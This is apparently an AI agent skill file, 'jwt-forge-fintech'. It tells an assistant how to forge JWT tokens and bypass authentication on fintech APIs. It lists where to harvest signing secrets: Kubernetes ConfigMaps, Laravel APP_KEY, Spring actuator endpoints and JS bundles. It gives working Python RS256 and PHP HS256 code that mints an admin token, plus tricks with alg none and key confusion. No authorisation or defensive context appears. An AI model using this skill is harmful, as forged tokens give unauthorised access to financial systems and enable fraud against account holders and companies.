---
name: jwt-forge-fintech
description: Forge JWT tokens using extracted keys (RSA private, HMAC secrets, APP_KEY) to bypass auth on fintech APIs. Use when the user mentions JWT forge, token forge, bypass auth JWT, APP_KEY, RSA private key.
category: custom
sources: phenom.ai, strix (Apache-2.0), artex, claude-red
---

---
name: jwt-forge-fintech
description: Forge JWT tokens using extracted keys (RSA private, HMAC secrets, APP_KEY) to bypass auth on fintech APIs. Use when the user mentions JWT forge, token forge, bypass auth JWT, APP_KEY, RSA private key.
---

# JWT Forge Fintech

## Key sources
1. **K8s ConfigMaps** — `USERVAR_JWT_HARD_PRIVATE`, `JWT_SECRET`
2. **Laravel APP_KEY** — `base64:XXX` in `.env` → decrypt session cookies
3. **Spring Boot** — `actuator/env` → `jwt.secret`
4. **GitLab/Nexus configs** — `local.php`, `application.properties`
5. **JS bundles** — hardcoded HMAC secrets

## Forge RS256 (Python)
```python
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding
import json, base64, time

def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

def forge(payload, pem_key):
    header = {"typ":"JWT","alg":"RS256"}
    msg = f"{b64url(json.dumps(header).encode())}.{b64url(json.dumps(payload).encode())}".encode()
    key = serialization.load_pem_private_key(pem_key.encode(), password=None)
    sig = key.sign(msg, padding.PKCS1v15(), hashes.SHA256())
    return f"{msg.decode()}.{b64url(sig)}"
```

## Forge HS256/HS512 (PHP via Jenkins)
```php
$header = base64url(json_encode(["typ"=>"JWT","alg"=>"HS256"]));
$payload = base64url(json_encode(["sub"=>"admin","roles"=>["ROLE_ADMIN"],"exp"=>time()+3600]));
$sig = base64url(hash_hmac("sha256","$header.$payload",$secret,true));
echo "$header.$payload.$sig";
```

## Laravel session forge
With APP_KEY, encrypt serialized session payload with AES-256-CBC + HMAC.

## Common JWT header tricks
- `"alg":"none"` — signature bypass
- `"alg":"HS256"` with RSA public key as secret — key confusion
- Expired token replay if server doesn't check `exp`
